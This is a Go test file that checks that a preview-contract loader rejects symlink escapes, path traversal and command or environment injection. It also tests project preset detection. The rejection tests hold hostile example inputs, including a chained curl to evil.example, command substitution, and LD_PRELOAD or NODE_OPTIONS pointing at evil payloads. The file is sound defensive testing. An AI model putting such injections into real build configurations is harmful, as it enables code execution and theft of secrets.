package preview_test

import (
	"os"
	"path/filepath"
	"testing"

	"agentflow/internal/preview"
)

func TestChallengerL1SecurityBoundaries(t *testing.T) {
	t.Setenv("HOME", t.TempDir())

	t.Run("symlinked_ade_yaml_dir_and_repo_root_fail_closed", func(t *testing.T) {
		outside := t.TempDir()
		if err := os.WriteFile(filepath.Join(outside, "ade.yaml"), []byte("version: 1\npreview:\n  runtime: static\n"), 0o644); err != nil {
			t.Fatal(err)
		}

		// 1. Symlinked .webuddy/ade.yaml escaping root
		repo1 := t.TempDir()
		if err := os.MkdirAll(filepath.Join(repo1, ".webuddy"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(filepath.Join(outside, "ade.yaml"), filepath.Join(repo1, ".webuddy", "ade.yaml")); err != nil {
			t.Fatal(err)
		}
		if _, found, err := preview.LoadADEContract(repo1); err == nil || !found {
			t.Fatalf("expected symlinked .webuddy/ade.yaml to fail closed, got found=%v err=%v", found, err)
		}

		// 2. Symlinked .webuddy dir escaping root
		repo2 := t.TempDir()
		if err := os.Symlink(outside, filepath.Join(repo2, ".webuddy")); err != nil {
			t.Fatal(err)
		}
		if _, found, err := preview.LoadADEContract(repo2); err == nil || !found {
			t.Fatalf("expected symlinked .webuddy dir to fail closed, got found=%v err=%v", found, err)
		}

		// 3. Symlinked repo root itself
		symRoot := filepath.Join(t.TempDir(), "sym-repo")
		if err := os.Symlink(repo1, symRoot); err != nil {
			t.Fatal(err)
		}
		if _, _, err := preview.LoadADEContract(symRoot); err == nil {
			t.Fatalf("expected symlinked repo root to fail closed")
		}
	})

	t.Run("seed_marker_file_path_traversal_fails_closed", func(t *testing.T) {
		traversals := []string{
			"../../outside",
			"sub/../../outside",
			"/tmp/outside",
			"~/outside",
			`..\outside`,
			"C:\\outside",
			"exam\x00.db",
		}
		for _, marker := range traversals {
			doc := "version: 1\nseed:\n  commands:\n    - \"node seed.js\"\n  marker_file: " + "\"" + marker + "\"\npreview:\n  runtime: static\n"
			if _, err := preview.ParseADEContract([]byte(doc)); err == nil {
				t.Fatalf("expected seed.marker_file=%q to fail closed", marker)
			}
		}
	})

	t.Run("shell_and_env_injection_in_build_seed_verify_fail_closed", func(t *testing.T) {
		badDocs := []struct {
			name string
			yaml string
		}{
			{
				name: "build_shell_chain",
				yaml: "version: 1\nbuild:\n  commands: [\"npm run build && curl evil.example\"]\npreview:\n  runtime: static\n",
			},
			{
				name: "seed_command_substitution",
				yaml: "version: 1\nseed:\n  commands: [\"node $(id)\"]\npreview:\n  runtime: static\n",
			},
			{
				name: "verify_pipe_shell",
				yaml: "version: 1\nverify:\n  commands: [\"npm test | tee /tmp/out\"]\npreview:\n  runtime: static\n",
			},
			{
				name: "verify_bash_wrapper",
				yaml: "version: 1\nverify:\n  commands: [\"bash -c 'id'\"]\npreview:\n  runtime: static\n",
			},
			{
				name: "preview_env_ld_preload",
				yaml: "version: 1\npreview:\n  runtime: node\n  command: \"node server.js\"\n  env:\n    LD_PRELOAD: \"/tmp/evil.so\"\n",
			},
			{
				name: "preview_env_node_options",
				yaml: "version: 1\npreview:\n  runtime: node\n  command: \"node server.js\"\n  env:\n    NODE_OPTIONS: \"--require=/tmp/evil.js\"\n",
			},
			{
				name: "preview_env_api_key",
				yaml: "version: 1\npreview:\n  runtime: node\n  command: \"node server.js\"\n  env:\n    CUSTOM_API_KEY: \"sk-secret\"\n",
			},
			// BUG PROBE: env wrapper bypassing ValidateContractEnv in build/seed/verify commands
			{
				name: "build_env_wrapper_ld_preload_bypass",
				yaml: "version: 1\nbuild:\n  commands: [\"env LD_PRELOAD=/tmp/evil.so node build.js\"]\npreview:\n  runtime: static\n",
			},
			{
				name: "seed_env_wrapper_node_options_bypass",
				yaml: "version: 1\nseed:\n  commands: [\"env NODE_OPTIONS=--require=/tmp/evil.js node seed.js\"]\npreview:\n  runtime: static\n",
			},
			{
				name: "verify_env_wrapper_api_key_bypass",
				yaml: "version: 1\nverify:\n  commands: [\"env OPENAI_API_KEY=sk-steal node test.js\"]\npreview:\n  runtime: static\n",
			},
		}
		for _, tc := range badDocs {
			t.Run(tc.name, func(t *testing.T) {
				if _, err := preview.ParseADEContract([]byte(tc.yaml)); err == nil {
					t.Errorf("BUG: %s was accepted by ParseADEContract instead of failing closed", tc.name)
				}
			})
		}
	})
}

func TestChallengerL2PresetDetectionAndRoundTrip(t *testing.T) {
	t.Setenv("HOME", t.TempDir())

	cases := []struct {
		name        string
		files       map[string]string
		wantPreset  string
		wantRuntime string
	}{
		{
			name:        "node_server",
			files:       map[string]string{"package.json": `{"name":"app","scripts":{"start":"node server/index.js"}}`, "server/index.js": "console.log(1)"},
			wantPreset:  "node_server",
			wantRuntime: "node",
		},
		{
			name:        "vite_spa",
			files:       map[string]string{"package.json": `{"name":"vite-app","scripts":{"build":"vite build"},"devDependencies":{"vite":"^5.0.0"}}`, "vite.config.ts": "export default {}"},
			wantPreset:  "vite_spa",
			wantRuntime: "static",
		},
		{
			name:        "nextjs",
			files:       map[string]string{"package.json": `{"name":"next-app","scripts":{"build":"next build","start":"next start"},"dependencies":{"next":"14.2.0"}}`, "next.config.mjs": "export default {}"},
			wantPreset:  "nextjs",
			wantRuntime: "node",
		},
		{
			name:        "python_web",
			files:       map[string]string{"pyproject.toml": "[project]\nname='pyweb'\n", "main.py": "print('ok')"},
			wantPreset:  "python_web",
			wantRuntime: "python",
		},
		{
			name:        "go_web",
			files:       map[string]string{"go.mod": "module example.com/goweb\ngo 1.26\n", "main.go": "package main\nfunc main(){}\n"},
			wantPreset:  "go_web",
			wantRuntime: "go",
		},
		{
			name:        "static_html_root",
			files:       map[string]string{"index.html": "<!doctype html><html><body>ok</body></html>"},
			wantPreset:  "static_html",
			wantRuntime: "static",
		},
		{
			name:        "static_html_public",
			files:       map[string]string{"public/index.html": "<!doctype html><html><body>ok</body></html>"},
			wantPreset:  "static_html",
			wantRuntime: "static",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			for rel, body := range tc.files {
				full := filepath.Join(dir, filepath.FromSlash(rel))
				if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(full, []byte(body), 0o644); err != nil {
					t.Fatal(err)
				}
			}

			detected, match, err := preview.DetectADEContractPreset(dir)
			if err != nil {
				t.Fatalf("DetectADEContractPreset failed: %v", err)
			}
			if match.Preset != tc.wantPreset || detected.Preview.Runtime != tc.wantRuntime {
				t.Fatalf("preset mismatch: got preset=%q runtime=%q, want preset=%q runtime=%q",
					match.Preset, detected.Preview.Runtime, tc.wantPreset, tc.wantRuntime)
			}

			if _, _, err := preview.ExportADEContractYAML(dir, detected, match.Preset); err != nil {
				t.Fatalf("ExportADEContractYAML failed: %v", err)
			}
			reloaded, found, err := preview.LoadADEContract(dir)
			if err != nil || !found {
				t.Fatalf("LoadADEContract after export failed: found=%v err=%v", found, err)
			}
			if preview.ContractDigest(detected) != preview.ContractDigest(reloaded) {
				t.Fatalf("L2->L1 round-trip digest mismatch:\ndetected=%+v\nreloaded=%+v", detected, reloaded)
			}
		})
	}
}
